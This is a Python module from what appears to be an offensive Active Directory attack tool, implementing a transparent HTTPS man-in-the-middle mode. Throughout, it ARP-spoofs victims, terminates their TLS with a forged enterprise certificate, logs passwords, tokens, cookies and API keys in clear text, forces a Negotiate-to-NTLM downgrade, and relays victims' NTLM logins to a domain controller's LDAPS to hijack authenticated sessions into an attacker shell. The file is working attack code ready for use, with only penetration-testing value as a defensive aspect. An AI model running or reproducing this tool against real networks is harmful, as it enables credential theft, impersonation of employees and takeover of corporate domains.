# -*- coding: utf-8 -*-
"""HTTPS mode: transparent MITM of an enterprise HTTPS/PKI service.

Terminates TLS with the ESC17 cert (SNI selection), cleanly relays to the real
server, and:
  - dumps credentials in the clear (Basic, Bearer, forms, cookies, API keys);
  - relays AD auth (NTLM) to ntlmrelayx, forcing a Negotiate->NTLM downgrade.
"""
import base64
import os
import re
import socket
import ssl
import threading
from datetime import datetime
from urllib.parse import parse_qs, unquote_plus

from .. import certreq
from ..certs import CertStore, enable_keylog, upstream_context
from ..logging_utils import cred, log
from ..net import (ARPSpoofer, Shutdown, enable_redirects, start_capture, exclude_targets,
                   expand_targets, is_ipv6, open_listeners, original_dst, start_accept_loops)
# Internal NTLM relay -> DC LDAPS: we reuse AS IS the BER/SPNEGO and the
# multi-session shell already written for the ldaps mode (no impacket, all handmade).
from .ldaps import (REG, LdapShell, _ber_int, _try_frame, _tlv, ldap_msg_info,
                    ntlm_message, _probe_whoami)


# SPNEGO OID 1.3.6.1.5.5.2 and NTLM OID 1.3.6.1.4.1.311.2.2.10 (BER-encoded, ready to paste).
_SPNEGO_OID = bytes([0x06, 0x06, 0x2B, 0x06, 0x01, 0x05, 0x05, 0x02])
_NTLM_OID = bytes([0x06, 0x0A, 0x2B, 0x06, 0x01, 0x04, 0x01,
                   0x82, 0x37, 0x02, 0x02, 0x0A])


def _spnego_init(type1):
    """GSSAPI negTokenInit { mechTypes=[NTLM], mechToken=Type1 } (first token, [APP 0] wrapper)."""
    mechtypes = _tlv(0xA0, _tlv(0x30, _NTLM_OID))          # mechTypes [0] SEQUENCE OF OID
    mechtoken = _tlv(0xA2, _tlv(0x04, type1))              # mechToken [2] OCTET STRING
    inner = _tlv(0xA0, _tlv(0x30, mechtypes + mechtoken))  # NegTokenInit [0] SEQUENCE
    return _tlv(0x60, _SPNEGO_OID + inner)                 # [APPLICATION 0] { OID, token }


def _spnego_resp(type3):
    """SPNEGO negTokenResp { responseToken=Type3 } (continuation token, no GSSAPI wrapper)."""
    return _tlv(0xA1, _tlv(0x30, _tlv(0xA2, _tlv(0x04, type3))))  # NegTokenResp [1]


def _ldap_bind_spnego(mid, spnego):
    """LDAPMessage { messageID, bindRequest SASL 'GSS-SPNEGO' credentials=<spnego> }."""
    sasl = _tlv(0xA3, _tlv(0x04, b"GSS-SPNEGO") + _tlv(0x04, spnego))  # authentication [3]
    op = _tlv(0x60, _ber_int(3) + _tlv(0x04, b"") + sasl)             # bindRequest [APP 0]
    return _tlv(0x30, _ber_int(mid) + op)


def _recv_ldap(sock, buf, timeout=15):
    """Reads ONE complete LDAPMessage (accumulates in buf). Returns (msg|None, remainder)."""
    sock.settimeout(timeout)
    try:
        while True:
            framed = _try_frame(buf)
            if framed:
                return framed
            data = sock.recv(65536)
            if not data:
                return None, buf
            buf += data
    finally:
        try:
            sock.settimeout(None)
        except Exception:
            pass

CRED_FIELD_RE = re.compile(
    r"(pass(word|wd)?|pwd|user(name)?|login|email|mail|otp|secret|"
    r"client_secret|api[_-]?key|token|access_token)", re.I)
HDR_AUTH_RE = re.compile(rb"^Authorization:\s*(\S+)\s+(\S+)", re.I | re.M)
HDR_APIKEY_RE = re.compile(rb"^(X-Api-Key|Api-Key|X-Auth-Token|X-Access-Token"
                           rb"|Authentication):\s*(.+)$", re.I | re.M)
HDR_COOKIE_RE = re.compile(rb"^Cookie:\s*(.+)$", re.I | re.M)
LOGIN_URL_RE = re.compile(r"(login|logon|signin|sign-in|auth|session|connect)", re.I)


# --------------------------------------------------------------------------- #
# Peek the SNI in the ClientHello (without consuming the bytes: MSG_PEEK)
# --------------------------------------------------------------------------- #
def _parse_sni(data):
    """Extracts the server_name (SNI) from a raw TLS ClientHello, or None."""
    try:
        if len(data) < 5 or data[0] != 0x16:          # record TLS handshake
            return None
        p = 5
        if len(data) < p + 4 or data[p] != 0x01:      # ClientHello
            return None
        p += 4 + 2 + 32                                # hs hdr + version + random
        if p + 1 > len(data):
            return None
        p += 1 + data[p]                               # session_id
        if p + 2 > len(data):
            return None
        p += 2 + int.from_bytes(data[p:p + 2], "big")  # cipher_suites
        if p + 1 > len(data):
            return None
        p += 1 + data[p]                               # compression_methods
        if p + 2 > len(data):
            return None
        ext_end = min(len(data), p + 2 + int.from_bytes(data[p:p + 2], "big"))
        p += 2
        while p + 4 <= ext_end:
            etype = int.from_bytes(data[p:p + 2], "big")
            elen = int.from_bytes(data[p + 2:p + 4], "big")
            p += 4
            if etype == 0x0000:                        # server_name
                q = p + 2                              # skip server_name_list length
                while q + 3 <= min(len(data), p + elen):
                    ntype = data[q]
                    nlen = int.from_bytes(data[q + 1:q + 3], "big")
                    q += 3
                    if ntype == 0x00 and q + nlen <= len(data):   # host_name
                        return data[q:q + nlen].decode("ascii", "ignore").rstrip(".").lower()
                    q += nlen
                return None
            p += elen
    except Exception:
        return None
    return None


def _peek_sni(sock):
    """Reads the ClientHello WITHOUT consuming it (MSG_PEEK) and extracts the SNI."""
    try:
        sock.settimeout(10)
        data = sock.recv(8192, socket.MSG_PEEK)
    except OSError:
        return None
    finally:
        try:
            sock.settimeout(None)
        except OSError:
            pass
    return _parse_sni(data or b"")


# --------------------------------------------------------------------------- #
# Credential extraction
# --------------------------------------------------------------------------- #
class CredSniffer:
    def __init__(self):
        self._seen = set()

    def _emit(self, host, url, kind, value):
        key = (host, kind, value)
        if key in self._seen:
            return
        self._seen.add(key)
        cred.info("  >>> [%s] %s  host=%s  url=%s", kind, value, host, url)

    def scan_request(self, host, request_line, headers, body):
        url = request_line.split(" ")[1] if " " in request_line else request_line

        for m in HDR_AUTH_RE.finditer(headers):
            scheme = m.group(1).decode(errors="replace")
            token = m.group(2).decode(errors="replace")
            low = scheme.lower()
            if low == "basic":
                try:
                    self._emit(host, url, "BASIC",
                               base64.b64decode(token).decode("utf-8", "replace"))
                except Exception:
                    self._emit(host, url, "BASIC?", token)
            elif low == "bearer":
                self._emit(host, url, "BEARER", token)
            elif low in ("ntlm", "negotiate"):
                self._emit(host, url, scheme.upper(), token[:80] + "...")
            else:
                self._emit(host, url, "AUTH:" + scheme, token)

        for m in HDR_APIKEY_RE.finditer(headers):
            self._emit(host, url, m.group(1).decode(),
                       m.group(2).decode(errors="replace").strip())

        for m in HDR_COOKIE_RE.finditer(headers):
            c = m.group(1).decode(errors="replace").strip()
            if re.search(r"(sess|auth|token|jwt|id)", c, re.I):
                self._emit(host, url, "COOKIE", c[:200])

        if body:
            self._scan_body(host, url, headers, body)
        if "?" in url and CRED_FIELD_RE.search(url):
            self._emit(host, url, "QUERY", url.split("?", 1)[1][:300])

    def _scan_body(self, host, url, headers, body):
        m = re.search(rb"^Content-Type:\s*(.+)$", headers, re.I | re.M)
        ctype = m.group(1).lower() if m else b""
        text = body.decode("utf-8", "replace")
        if (b"application/x-www-form-urlencoded" in ctype
                or ("=" in text and "&" in text)):
            try:
                parsed = parse_qs(text, keep_blank_values=True)
                hits = {k: v for k, v in parsed.items() if CRED_FIELD_RE.search(k)}
                # on a login URL we output the WHOLE form
                fields = parsed if (LOGIN_URL_RE.search(url) and parsed) else hits
                if fields:
                    flat = "  ".join(f"{k}={unquote_plus(v[0])}"
                                     for k, v in fields.items())
                    self._emit(host, url, "FORM", flat)
                    return
            except Exception:
                pass
        for m in re.finditer(r'"([^"]+)"\s*:\s*"([^"]*)"', text):
            if CRED_FIELD_RE.search(m.group(1)):
                self._emit(host, url, "JSON", f"{m.group(1)}={m.group(2)}")


# --------------------------------------------------------------------------- #
# Connection: HTTP/1.1 request/response loop (transparent relay + sniff)
# --------------------------------------------------------------------------- #
class ProxyConn(threading.Thread):
    sniffer = CredSniffer()
    logdir = "."
    certstore = None
    upstream_verify = False
    relay_to = None       # (host, port) of the ntlmrelayx HTTP server
    relay_mode = "off"    # off | ntlm | always
    relay_ips = set()
    # --ldap-shell: INTERNAL NTLM relay (adecrypt itself shuttles Type1/2/3 to the
    # DC's LDAPS, without ntlmrelayx), then grabs the authenticated LDAP session in the shell.
    ldap_shell_mode = False
    ldap_dc = None            # DC HOST (LDAPS 636) targeted by the internal relay
    ldap_shell = None         # shared LdapShell instance (multi-session pool)
    keep_hijack = False       # grab EVERY bind (default: 1 per identity)

    def __init__(self, client_sock):
        super().__init__(daemon=True)
        self.client = client_sock
        self._ldap_up = None      # LDAPS socket to the DC (NTLM shuttle, lifetime = HTTP conn)
        self._ldap_buf = b""      # leftover LDAP framing between Type1 and Type3

    explicit_proxy = False    # --intercept: clients send CONNECT, destination comes from it

    def _orig_dst(self):
        if self.explicit_proxy:
            return self._read_connect()
        return original_dst(self.client)

    def _read_connect(self):
        """Explicit proxy: read the client's `CONNECT host:port`, answer 200, return (host, port).

        The client sends its ClientHello only after the 200, so nothing else is buffered."""
        buf = b""
        while b"\r\n\r\n" not in buf:
            chunk = self.client.recv(4096)
            if not chunk or len(buf) > 65536:
                raise OSError("no CONNECT request")
            buf += chunk
        request_line = buf.split(b"\r\n", 1)[0].decode("latin1").split()
        if len(request_line) < 2 or request_line[0].upper() != "CONNECT":
            self.client.sendall(b"HTTP/1.1 405 Method Not Allowed\r\nConnection: close\r\n\r\n")
            raise OSError("not a CONNECT request")
        target = request_line[1]
        if ":" in target and not target.endswith("]"):
            host, _, port = target.rpartition(":")
            port = int(port) if port.isdigit() else 443
        else:
            host, port = target, 443
        host = host.strip("[]")
        self.client.sendall(b"HTTP/1.1 200 Connection established\r\n\r\n")
        return host, port

    def _passthrough(self, peer, ip, port, sni):
        """Transparent TCP relay: we do NOT terminate TLS (stays end-to-end).
        The ClientHello (peeked, not consumed) leaves with the first read."""
        up = None
        try:
            up = socket.create_connection((ip, port), timeout=15)
            log.debug("[PASS] %s -> %s:%d (host=%s) - transparent relay (not intercepted)",
                      peer, ip, port, sni or "?")
            t = threading.Thread(target=self._pipe, args=(up, self.client), daemon=True)
            t.start()
            self._pipe(self.client, up)
        except Exception as e:
            log.debug("[PASS] %s relay failed: %s", peer, e)
        finally:
            self._close(self.client)
            self._close(up)

    @staticmethod
    def _pipe(src, dst):
        try:
            while True:
                b = src.recv(65536)
                if not b:
                    break
                dst.sendall(b)
        except Exception:
            pass
        try:
            dst.shutdown(socket.SHUT_WR)
        except Exception:
            pass

    def run(self):
        peer = self.client.getpeername()[0]
        try:
            real_ip, real_port = self._orig_dst()
        except Exception as e:
            log.debug("SO_ORIGINAL_DST failed (%s) - local connection?", e)
            self.client.close()
            return

        # Peek the ClientHello (without consuming it) -> SNI. We intercept ONLY internal traffic;
        # everything else (external, or no SNI) goes through the transparent relay: TLS stays
        # end-to-end victim<->real server (no fake cert -> no "bad certificate" on the
        # Zoom/external side even if its IP falls within --only-ips).
        sni = _peek_sni(self.client)
        if not self.explicit_proxy and not (sni and self.certstore.is_internal(sni)):
            return self._passthrough(peer, real_ip, real_port, sni)

        try:
            tls_client = self.certstore.base_context().wrap_socket(
                self.client, server_side=True)
        except Exception as e:
            log.debug("[TLS] client handshake %s failed: %s", peer, e)
            self.client.close()
            return

        host = getattr(tls_client, "_adecrypt_sni", None) or sni or real_ip
        log.info("[CONN] %s -> %s:%d (host=%s)", peer, real_ip, real_port, host)

        relay_active = bool(self.relay_to) and (
            self.relay_mode == "always" or real_ip in self.relay_ips)
        if relay_active:
            log.info("[RELAY] connection routed to ntlmrelayx %s", self.relay_to)

        cli_rf = tls_client.makefile("rb")
        upstream = up_rf = relay = relay_rf = None
        try:
            while True:
                msg = self._read_http(cli_rf, is_response=False)
                if msg is None:
                    break
                reqline, headers, body, raw = msg
                try:
                    self.sniffer.scan_request(
                        host, reqline.decode("latin1").strip(), headers, body)
                except Exception as e:
                    log.debug("sniff err: %s", e)

                method = reqline.split(b" ", 1)[0].upper()
                if body and method in (b"POST", b"PUT", b"PATCH"):
                    self._dump_request(host, reqline, headers, body)

                # --ldap-shell: we intercept the victim's NTLM and relay it OURSELVES
                # to the DC's LDAPS (instead of forwarding to the real IIS). On a successful bind -> shell.
                if self.ldap_shell_mode:
                    verdict = self._ldap_shell_relay(tls_client, headers, peer, host)
                    if verdict == "close":
                        break
                    if verdict == "keep":
                        continue            # request handled: we do NOT forward to the upstream

                # proactive switch if the client already sends NTLM/Negotiate
                if (self.relay_to and not relay_active
                        and self.relay_mode == "ntlm" and self._has_ntlm(headers)):
                    log.info("[RELAY] client NTLM/Negotiate on %s -> relay %s",
                             host, self.relay_to)
                    relay_active = True
                    upstream, up_rf = self._close(upstream), None

                if relay_active:
                    if relay is None:
                        relay = socket.create_connection(self.relay_to, timeout=15)
                        relay_rf = relay.makefile("rb")
                    us, us_rf = relay, relay_rf
                else:
                    if upstream is None:
                        upstream = self._connect_real(real_ip, real_port, host)
                        up_rf = upstream.makefile("rb")
                    us, us_rf = upstream, up_rf

                us.sendall(raw)
                resp = self._read_http(us_rf, is_response=True)
                if resp is None:
                    break
                r_status, r_headers, r_body, r_raw = resp
                self._sniff_response(host, r_status, r_headers)

                # transparent Negotiate->NTLM downgrade + relay switch
                if (self.relay_to and not relay_active
                        and self.relay_mode in ("ntlm", "auto")):
                    new_headers = self._downgrade_www_auth(r_status, r_headers)
                    if new_headers is not None:
                        r_raw = r_status + new_headers + b"\r\n" + r_body
                        log.info("[RELAY] AD challenge (Negotiate) on %s -> "
                                 "NTLM downgrade + relay %s", host, self.relay_to)
                        relay_active = True
                        upstream, up_rf = self._close(upstream), None

                # --ldap-shell: same Negotiate->NTLM downgrade (Kerberos not relayable), but we
                # stay on the real IIS -> the victim resends a Type1 we will capture on the next round.
                if self.ldap_shell_mode:
                    new_headers = self._downgrade_www_auth(r_status, r_headers)
                    if new_headers is not None:
                        r_raw = r_status + new_headers + b"\r\n" + r_body
                        log.info("[RELAY] AD challenge (Negotiate) on %s -> NTLM downgrade "
                                 "(internal LDAP relay -> DC %s)", host, self.ldap_dc)

                tls_client.sendall(r_raw)
                if (self._conn_close(headers) or self._conn_close(r_headers)
                        or self._conn_close(r_status)):
                    break
        except Exception as e:
            log.debug("[CONN] end/error: %s", e)
        finally:
            for s in (tls_client, upstream, relay):
                self._close(s)

    # --- upstream / helpers ------------------------------------------------ #
    def _connect_real(self, real_ip, real_port, host):
        ctx = ssl.create_default_context()
        if not self.upstream_verify:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        ctx.set_alpn_protocols(["http/1.1"])
        enable_keylog(ctx)
        raw = socket.create_connection((real_ip, real_port), timeout=15)
        sni = host if not host.replace(".", "").isdigit() else None
        return ctx.wrap_socket(raw, server_hostname=sni)

    @staticmethod
    def _close(sock):
        try:
            if sock:
                sock.close()
        except Exception:
            pass
        return None

    def _dump_request(self, host, reqline, headers, body):
        try:
            d = os.path.join(self.logdir, "requests")
            os.makedirs(d, exist_ok=True)
            path = os.path.join(d, f"{datetime.now():%H%M%S_%f}_{host}.http")
            with open(path, "wb") as f:
                f.write(reqline + headers + b"\r\n" + body)
            log.info("[POST] %s %s -> %s", host,
                     reqline.decode("latin1").strip(), path)
        except Exception as e:
            log.debug("dump err: %s", e)

    def _sniff_response(self, host, status_line, headers):
        m = re.findall(rb"^WWW-Authenticate:\s*(NTLM|Negotiate)", headers, re.I | re.M)
        if m:
            log.info("[AUTH] %s requests %s (relayable via --relay-mode ntlm)",
                     host, b"/".join(sorted(set(m))).decode())

    # --- internal NTLM relay -> DC LDAPS (--ldap-shell) ---------------- #
    def _ldap_shell_relay(self, tls_client, headers, peer, host):
        """NTLM shuttle between the victim's HTTP auth and a SASL GSS-SPNEGO bind to the
        DC's LDAPS (no crypto computation: we carry the raw tokens). Returns:
          None    -> request without NTLM: let the normal flow proceed (triggers the 401 Negotiate);
          "keep"  -> request handled, keep the connection (Type2 challenge sent back);
          "close" -> request handled, close the connection (bind finished / failed)."""
        m = re.search(rb"^Authorization:\s*NTLM\s+(\S+)", headers, re.I | re.M)
        if not m:
            return None
        try:
            token = base64.b64decode(m.group(1))
        except Exception:
            return None
        if token[:8] != b"NTLMSSP\x00" or len(token) < 12:
            return None
        mtype = int.from_bytes(token[8:12], "little")

        if mtype == 1:
            # Type1 received -> open LDAPS to the DC + SASL GSS-SPNEGO bind (negTokenInit).
            log.info("[RELAY] %s : NTLM Type1 received -> LDAPS bind to DC %s:636",
                     host, self.ldap_dc)
            try:
                raw = socket.create_connection((self.ldap_dc, 636), timeout=15)
                self._ldap_up = upstream_context().wrap_socket(raw, server_hostname=None)
            except Exception as e:
                log.warning("[RELAY] LDAPS connect to DC %s failed: %s", self.ldap_dc, e)
                self._http_min(tls_client, b"502 Bad Gateway")
                return "close"
            try:
                self._ldap_up.sendall(_ldap_bind_spnego(1, _spnego_init(token)))
                resp, self._ldap_buf = _recv_ldap(self._ldap_up, self._ldap_buf)
            except Exception as e:
                log.warning("[RELAY] DC bind (Type1) failed: %s", e)
                self._ldap_up = self._close(self._ldap_up)
                self._http_min(tls_client, b"502 Bad Gateway")
                return "close"
            _, optag, rc = ldap_msg_info(resp) if resp else (None, None, None)
            type2 = ntlm_message(resp) if resp else None
            if optag != 0x61 or rc != 14 or not type2:
                log.warning("[RELAY] unexpected bindResponse (optag=%s rc=%s, type2=%s) "
                            "- expected saslBindInProgress(14) with Type2",
                            optag, rc, bool(type2))
                self._ldap_up = self._close(self._ldap_up)
                self._http_min(tls_client, b"502 Bad Gateway")
                return "close"
            log.info("[RELAY] %s : DC returned Type2 (challenge) -> 401 NTLM to victim", host)
            b64 = base64.b64encode(type2)
            # 401 WITHOUT Connection: close: NTLM/HTTP is connection-oriented, the victim will send
            # the Type3 over THIS same TCP socket.
            tls_client.sendall(b"HTTP/1.1 401 Unauthorized\r\n"
                               b"WWW-Authenticate: NTLM " + b64 + b"\r\n"
                               b"Content-Length: 0\r\n\r\n")
            return "keep"

        if mtype == 3:
            # Type3 received -> we complete the bind on the SAME LDAP socket (negTokenResp).
            if self._ldap_up is None:
                log.warning("[RELAY] %s : NTLM Type3 without prior Type1 (no LDAP socket)", host)
                return None
            log.info("[RELAY] %s : NTLM Type3 received -> completing bind to DC", host)
            try:
                self._ldap_up.sendall(_ldap_bind_spnego(2, _spnego_resp(token)))
                resp, self._ldap_buf = _recv_ldap(self._ldap_up, self._ldap_buf)
            except Exception as e:
                log.warning("[RELAY] DC bind (Type3) failed: %s", e)
                self._ldap_up = self._close(self._ldap_up)
                self._http_min(tls_client, b"500 Internal Server Error")
                return "close"
            _, optag, rc = ldap_msg_info(resp) if resp else (None, None, None)
            if optag == 0x61 and rc == 0:
                log.warning("[HIJACK] %s : NTLM relay bind SUCCEEDED on DC %s -> attaching "
                            "the authenticated LDAPS session to the shell", host, self.ldap_dc)
                up = self._ldap_up
                self._ldap_up = None        # transferred to the shell: do NOT close it here
                up_lock = threading.Lock()
                try:
                    up.settimeout(None)     # long-lived session (blocking recv)
                except Exception:
                    pass
                # identity read NOW (sole reader of `up`), then dedup per account.
                identity = _probe_whoami(up, up_lock)
                if not self.keep_hijack and REG.identity_seen(identity):
                    log.info("[HIJACK] %s : identity %s already hijacked -> dropping duplicate",
                             host, identity)
                    self._close(up)
                else:
                    # attach() probes the RootDSE (domain NC) and starts the console once.
                    self.ldap_shell.attach(up, up_lock, "", peer, identity)
                self._http_min(tls_client, b"200 OK",
                               b"<html><body>OK</body></html>")
                return "close"
            log.warning("[RELAY] %s : bind FAILED (optag=%s rc=%s) - creds not relayable "
                        "(Kerberos-only? mechListMIC?)", host, optag, rc)
            self._ldap_up = self._close(self._ldap_up)
            self._http_min(tls_client, b"401 Unauthorized")
            return "close"

        return None

    @staticmethod
    def _http_min(tls_client, status, body=b""):
        """Minimal HTTP response (Connection: close) so the browser does not hang."""
        try:
            tls_client.sendall(b"HTTP/1.1 " + status + b"\r\n"
                               b"Content-Length: " + str(len(body)).encode() + b"\r\n"
                               b"Connection: close\r\n\r\n" + body)
        except Exception:
            pass

    # --- HTTP reading / parsing ------------------------------------------- #
    def _read_http(self, rf, is_response):
        start = rf.readline()
        if not start:
            return None
        raw = bytearray(start)
        headers = bytearray()
        while True:
            line = rf.readline()
            if not line:
                break
            raw += line
            if line in (b"\r\n", b"\n"):
                break
            headers += line
        body = b""
        cl = self._content_length(headers)
        if cl > 0:
            body = rf.read(cl)
            raw += body
        elif self._is_chunked(headers):
            body, craw = self._read_chunked(rf)
            raw += craw
        elif is_response:
            code = self._status_code(start)
            has_body = not (code in (204, 304) or 100 <= code < 200)
            if has_body and (self._conn_close(start) or self._conn_close(headers)
                             or b"HTTP/1.0" in start):
                body = rf.read()
                raw += body
        return bytes(start), bytes(headers), bytes(body), bytes(raw)

    @staticmethod
    def _downgrade_www_auth(status_line, headers):
        """401 Negotiate/NTLM -> NTLM only (relayable + transparent in the Intranet zone)."""
        if ProxyConn._status_code(status_line) != 401:
            return None
        if not re.search(rb"^WWW-Authenticate:\s*(Negotiate|NTLM)", headers,
                         re.I | re.M):
            return None
        cleaned = re.sub(rb"^WWW-Authenticate:.*\r?\n", b"", headers, flags=re.I | re.M)
        return cleaned + b"WWW-Authenticate: NTLM\r\n"

    @staticmethod
    def _status_code(start_line):
        try:
            return int(start_line.split(b" ")[1])
        except Exception:
            return 0

    @staticmethod
    def _has_ntlm(headers):
        return bool(re.search(rb"^Authorization:\s*(NTLM|Negotiate)\s",
                              headers, re.I | re.M))

    @staticmethod
    def _conn_close(blob):
        return bool(re.search(rb"^Connection:\s*close", blob, re.I | re.M))

    @staticmethod
    def _content_length(headers):
        m = re.search(rb"^Content-Length:\s*(\d+)", headers, re.I | re.M)
        return int(m.group(1)) if m else 0

    @staticmethod
    def _is_chunked(headers):
        return bool(re.search(rb"^Transfer-Encoding:.*chunked", headers, re.I | re.M))

    @staticmethod
    def _read_chunked(rf):
        body, raw = bytearray(), bytearray()
        while True:
            size_line = rf.readline()
            raw += size_line
            if not size_line:
                break
            try:
                size = int(size_line.strip().split(b";")[0], 16)
            except ValueError:
                break
            if size == 0:
                raw += rf.readline()
                break
            chunk = rf.read(size)
            body += chunk
            raw += chunk
            raw += rf.readline()
        return bytes(body), bytes(raw)


# --------------------------------------------------------------------------- #
# Mode entry point
# --------------------------------------------------------------------------- #
def run(args):
    targets = exclude_targets(expand_targets(args.targets or ""), args.exclude)
    ports = [int(p) for p in args.ports.split(",")]
    log.info("[*] %d target(s) to spoof%s", len(targets),
             f" (excluded: {args.exclude})" if args.exclude else "")
    if len(targets) > 32:
        log.warning("[!] %d targets = massive ARP spoofing: heavy network impact, "
                    "noisy and detectable. Narrow down if possible.", len(targets))

    dyn = certreq.cache_from_args(args, os.path.join(args.logdir, "certs"),
                                  alpn=["http/1.1"])
    ProxyConn.certstore = CertStore(args.certdir, args.cert, args.key, args.pfx,
                                    args.pfx_pass, alpn=["http/1.1"], dyn=dyn)
    ProxyConn.logdir = args.logdir
    ProxyConn.upstream_verify = args.verify_upstream

    if args.relay_to:
        h, _, p = args.relay_to.partition(":")
        ProxyConn.relay_to = (h, int(p or 80))
        ProxyConn.relay_mode = args.relay_mode if args.relay_mode != "off" else "ntlm"
        if args.relay_ips:
            ProxyConn.relay_ips = {i.strip() for i in args.relay_ips.split(",")}
        log.info("[RELAY] active -> ntlmrelayx %s (mode=%s, ips=%s)",
                 ProxyConn.relay_to, ProxyConn.relay_mode,
                 ProxyConn.relay_ips or "auto")

    if args.ldap_shell is not None:
        dc = args.ldap_dc or args.ca_dc_ip
        if not dc:
            raise SystemExit("[!] --ldap-shell requires --ldap-dc (or --ca-dc-ip) : the DC "
                             "whose LDAPS receives the internal NTLM relay")
        if args.relay_to:
            log.warning("[SHELL] --ldap-shell overrides --relay-to : adecrypt relays the NTLM "
                        "internally to the DC's LDAPS (ntlmrelayx not used)")
            ProxyConn.relay_to = None
        ProxyConn.ldap_shell_mode = True
        ProxyConn.ldap_dc = dc
        ProxyConn.ldap_shell = LdapShell(args.ldap_shell)
        ProxyConn.keep_hijack = args.keep_hijack
        log.info("[SHELL] internal NTLM->LDAPS relay to DC %s -> multi-session LDAP shell "
                 "(connect: nc <attacker> %d)", dc, args.ldap_shell)

    socks = open_listeners(args, args.proxy_port, "TLS")

    only_ips = ([i.strip() for i in args.only_ips.split(",") if i.strip()]
                if args.only_ips else None)
    shutdown = Shutdown()
    spoofer = None
    ProxyConn.explicit_proxy = args.intercept
    if args.intercept:
        log.info("[INTERCEPT] explicit proxy on :%d - clients CONNECT to this host; "
                 "no REDIRECT, no ARP", args.proxy_port)
    else:
        enable_redirects(args, shutdown, ports, args.proxy_port, only_ips)
    start_capture(args, shutdown, ports)
    if not (args.no_arp or args.no_spoofing or args.intercept):
        spoofer = ARPSpoofer(targets, args.gateway, args.interface,
                             extra_peers=[i for i in only_ips or [] if not is_ipv6(i)])
        spoofer.start()
        shutdown.register(spoofer.stop)

    start_accept_loops(socks, shutdown, ProxyConn)
    log.info("[*] Waiting for HTTPS traffic... (Ctrl-C to stop)")
    log.info("[*] Credentials -> %s/credentials.txt", args.logdir)
    shutdown.serve_forever()
